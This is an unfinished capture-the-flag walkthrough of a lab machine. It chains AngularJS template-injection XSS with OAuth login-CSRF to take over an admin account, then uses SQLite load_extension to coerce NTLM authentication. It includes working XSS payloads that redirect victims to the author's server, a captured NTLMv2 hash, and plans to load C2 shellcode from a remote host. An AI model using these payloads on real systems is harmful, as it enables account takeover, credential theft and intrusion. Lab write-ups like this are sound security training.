# Enumeration
## Open ports
```python
❯❯❯ nmap -p- --min-rate=2000 -sT -Pn 10.129.6.67 -vv   

❯❯❯ nmap -p- --min-rate=2000 -sT -Pn 10.129.6.67 -vv                                    
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-29 16:59 +0000
Initiating Parallel DNS resolution of 1 host. at 16:59
Completed Parallel DNS resolution of 1 host. at 16:59, 0.50s elapsed
Initiating Connect Scan at 16:59
Scanning 10.129.6.67 [65535 ports]
Discovered open port 80/tcp on 10.129.6.67
Connect Scan Timing: About 48.62% done; ETC: 17:00 (0:00:32 remaining)
Discovered open port 5985/tcp on 10.129.6.67
Completed Connect Scan at 17:00, 65.67s elapsed (65535 total ports)
Nmap scan report for 10.129.6.67
Host is up, received user-set (0.014s latency).
Scanned at 2026-12-29 16:59:51 GMT for 66s
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE REASON
80/tcp   open  http    syn-ack
5985/tcp open  wsman   syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 66.20 seconds
```

## Nmap
```python
❯❯❯ nmap -p 80,5985 -A --min-rate=2000 -Pn -sT 10.129.6.67                               
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-29 17:01 +0000
Nmap scan report for 10.129.6.67
Host is up (0.014s latency).

PORT     STATE SERVICE VERSION
80/tcp   open  http    Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to http://eloquia.htb/
|_http-server-header: Microsoft-IIS/10.0
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
Aggressive OS guesses: Microsoft Windows Server 2019 (97%), Microsoft Windows 10 1903 - 22H2 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Its running IIS 10.0 which is vulnerable to NemesIIS, but this is unintended as this exploit was discovered after the machines release
# HTTP (80)

![](Pasted%20image%2020261229170326.png)

Going to the IP in the browser shows a redirect to this domain

![1059](Pasted%20image%2020261229170553.png)

There is a few bits of functionality here:
- Register / login
- Article create (Need an account to do this)
- Contact
- Article search / Article visit (Uses URL parameter)

Ill register an account on the platform and login

![](Pasted%20image%2020261229172826.png)

There is quite a lot running on this site

![660](Pasted%20image%2020261229174544.png)

Once logged in i can see there is a Oauth2 provider called `qooqle.htb`, once adding this to `/etc/hosts` i can set it up and get this screen

![755](Pasted%20image%2020261229174740.png)

I can now create an account here, since my other logon will not work, then im shown this 

Now the account is reigstered ill go back connect my accounts

![1120](Pasted%20image%2020261229174944.png)

![](Pasted%20image%2020261229174952.png)

Ill authorize this

At this point i cannot do anything more with this, but im thinking this may come back into it later on

# AngularJS exploit (CVE-2025-2336)

CVE-2025-2336 is a **Medium-severity (CVSS 4.8) sanitization bypass** in AngularJS's ngSanitize module affecting versions >=1.3.1 through 1.8.3.

Issue: Improper sanitization of href and xlink:href attributes in SVG `<image>` elements lets attackers bypass image source restrictions, enabling content spoofing and potential DoS via oversized images (CWE-791). ⁠

No official fix: AngularJS is End-of-Life; no patched version exists upstream. ⁠ Public PoC exists but exploitation rate is low (EPSS ~0.39%). ⁠

Mitigations: Debian has released fixed packages (DLA-4242-1 for bullseye, 1.8.3-1+deb12u1 for bookworm); Ubuntu issued USN-7958-1. ⁠ HeroDevs offers commercial NES patches (v1.9.9, v1.5.25, v1.4.16), or migrate to Angular (v2+).

https://thecybersecguru.com/exploits/cve-2025-2336-angularjs-xss-fix/

After some research of the technologies on the site, i find this one which is interesting and matches up with the next thing i want to test, the article editor

![1128](Pasted%20image%2020261229192501.png)

To publish an article it accepts an optional banner image, a title and the main body

![](Pasted%20image%2020261229193114.png)

Ill create an article, i see it strips `<script>` tags, and further testing shows it also strips `<img>`

It does allow HTML however, `<b>` allows me to make things bold

Links also work

## The template injection

![](Pasted%20image%2020261229193431.png)

```python
This is a test, {{7*7}}
```

There is template injection here

## Triggering XSS

![](Pasted%20image%2020261229194456.png)

![](Pasted%20image%2020261229194511.png)

With a lot of research and with the help of AI i can craft a payload to trigger XSS

```python
<span ng-click="$event.view.alert('XSS')">DefoNotXSS</span>
```

The downside to this payload, is that it requires a click on `DefoNotXSS`

I can modify `ng-click` to `ng-focus` to make it trigger on focus

```python
<span tabindex="-1" autofocus ng-focus="$event.view.location='http://10.10.14.183/test.txt'">DefoNotXSS</span>
```

Ill adapt the payload to reach out to my webserver using `ng-focus` and also using autofocus to make this more reliable

Ill create another article with this payload......

```python
❯❯❯ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.10.14.183 - - [29/Dec/2026 20:03:52] code 404, message File not found
10.10.14.183 - - [29/Dec/2026 20:03:52] "GET /test.txt HTTP/1.1" 404 -
```

I get a request on my server

Now i have a working payload i need to figure out how i can weaponize this

# Chaining XSS in article creation with qooqle oauth abuse

![](Pasted%20image%2020261229201303.png)

Ill proxy the process of me logging in with qooqle

The middle 4 are the most interesting, the first is just the request to the login page, and the last request is the get request to the page after login

There is a report feature on the published articles, this could be a way of getting the article in front of the admin to trigger the XSS

So if i can craft an xss payload that redirects them to the oauth endpoint `/accounts/oauth2/qooqle/callback/?code=<code>`

This should mean i can login as the admin through qooqle 

Upon clicking `Login with qooqle` it sends a GET request to `/accounts/oauth2/qooqle/authorize/`, this then makes a GET request to `/oauth2/authorize/?client_id=riQBUyAa4UZT3Y1z1HUf3LY7Idyu8zgWaBj4zHIi&response_type=code&redirect_uri=http://eloquia.htb/accounts/oauth2/qooqle/callback/`, this is where the authorize page is, once authorize is clicked it sends the POST request to authorize it, in the response there is the code which is used to log in on `eloguia.htb`

So the attack path is try to get the admin to see the article to trigger the XSS chain eventually getting the admin to use a code i create which would link the admin's Eloquia account and my attacker qooqle identity

```python
<span tabindex="-1" autofocus ng-focus="$event.view.location='http://eloquia.htb/accounts/oauth2/qooqle/callback/?code=<fresh-code>'">DefoNotXSS</span>
```

So this is the payload, ill login with qooqle to get a new code, then embed this in the payload and create a new article and then report this article to get it infront of the admin, they will then be redirected to the callback endpoint, linking their eloquia account to my qooqle identity

The tricky part in this is that the code it single use, and the application logic automatically takes the code and logs you in

I only retrieve the code after authorize is clicked, but after that it automatically takes the code from that response and uses it in the GET request to the callback endpoint. So ill have to stop the redirect after receiving the code before it redirects

I can do this with caidos intercept feature, this will allow me to control every request and every response, i will be able to control the logic, essentially stopping the automatic redirect to the eloquia callback endpoint

![](Pasted%20image%2020261229212059.png)

Ill ensure both requests and responses are visible in intercept

To do this however ill need another account in another tab that isnt being proxyed to grab the code and place it in the XSS payload then create and report the article

![](Pasted%20image%2020261229212425.png)

Ive created another account `hacker` in another tab that ISNT being proxyed, this is going to be the account to publish the article and place the code from the proxyed session in the XSS payload then report it

Ill create a python script that starts a server on my machine and ill use the `hacker` account to redirect here then redirect the victim to the callback endpoint

![](Pasted%20image%2020261230181528.png)

Ill publish the article with this payload to redirect them to my server then immediately report it

```python
❯❯❯ python3 exploit.py
[+] Logged into Eloquia as ethan
[+] Logged into Qooqle as ethan
Running on all addresses (0.0.0.0)
Press CTRL+C to quit
[+] Redirecting victim to http://eloquia.htb/accounts/oauth2/qooqle/callback/?code=fY67wUFDA1jSd2kKSNbLCDKpzcGokj
10.10.14.183 - - [30/Dec/2026 18:15:38] "GET /start HTTP/1.1" 302 -
[+] Redirecting victim to http://eloquia.htb/accounts/oauth2/qooqle/callback/?code=kOMF7msUKSQpq9kVgSKKEAw283KZVG
10.129.244.81 - - [30/Dec/2026 18:16:21] "GET /start HTTP/1.1" 302 -
```

Then with my server already running i can 

Then ill log out of eloquia and log back in.....

![](Pasted%20image%2020261230182139.png)

I am now the admin

# Access to admin panel

![613](Pasted%20image%2020261230182207.png)

I now have access to the admin panel

# Beacon as `web`

![](Pasted%20image%2020261230182353.png)

This admin panel allows me to play around with SQL queries

https://hacktricks.wiki/en/pentesting-web/sql-injection/sqlite-injection.html

I can dump hashes from one table but none crack sadly

```python
SELECT load_extension('\\10.10.14.183\test','DllMain');

[SMB] NTLMv2-SSP Client   : 10.129.244.81
[SMB] NTLMv2-SSP Username : ELOQUIA\web
[SMB] NTLMv2-SSP Hash     : web::ELOQUIA:a87ae71204246d40:660996000079C3EF1E2C10C3FEA1FC63:010100000000000080E0CC378C98DD0177E7C3266AF1F4F000000000020008004400420052004C0001001E00570049004E002D004D00570032004D0037005A0052005700590051005A0004003400570049004E002D004D00570032004D0037005A0052005700590051005A002E004400420052004C002E004C004F00430041004C00030014004400420052004C002E004C004F00430041004C00050014004400420052004C002E004C004F00430041004C000700080080E0CC378C98DD0106000400020000000800300030000000000000000000000000200000BFEA6F314C166F2167ED372664C1FF1254111A11B9B6E5F5CCE1666371F0536D0A001000000000000000000000000000000000000900220063006900660073002F00310030002E00310030002E00310034002E003100380033000000000000000000
[*] Skipping previously captured hash for ELOQUIA\web
[*] Skipping previously captured hash for ELOQUIA\web
```

So i coerced auth to my machine and it shows the app is running as `web` but this hash also does not crack!

But this also tells me that `load_extension` is allowed here, i can use this and pull from a malicious DLL

So im going to assumde defender is on, so i cannot just throw a msfvenom DLL at it, becuase of this ill spin up my adaptix server

![](Pasted%20image%2020261230185908.png)

Ill first start a listener on port 443

From this ill generate `http.x64.bin` which is shellcode which ill load into memory using a shellcode loader

```python
python3 -m http.server 80
```

Ill host the shellcode on my server

Now im not showing my shellcode loader since i dont want it signatured by microsoft, but in there is functionality to pull `http.x64.bin` from `http://10.10.14.183/` and load it into memory

So i cannot load this DLL through a UNC path, as windows does not allows this using guest access, creds are needed and cannot be passed in `load_extension`

![770](Pasted%20image%2020261230190717.png)

There is a upload feature however

UNFINISHED



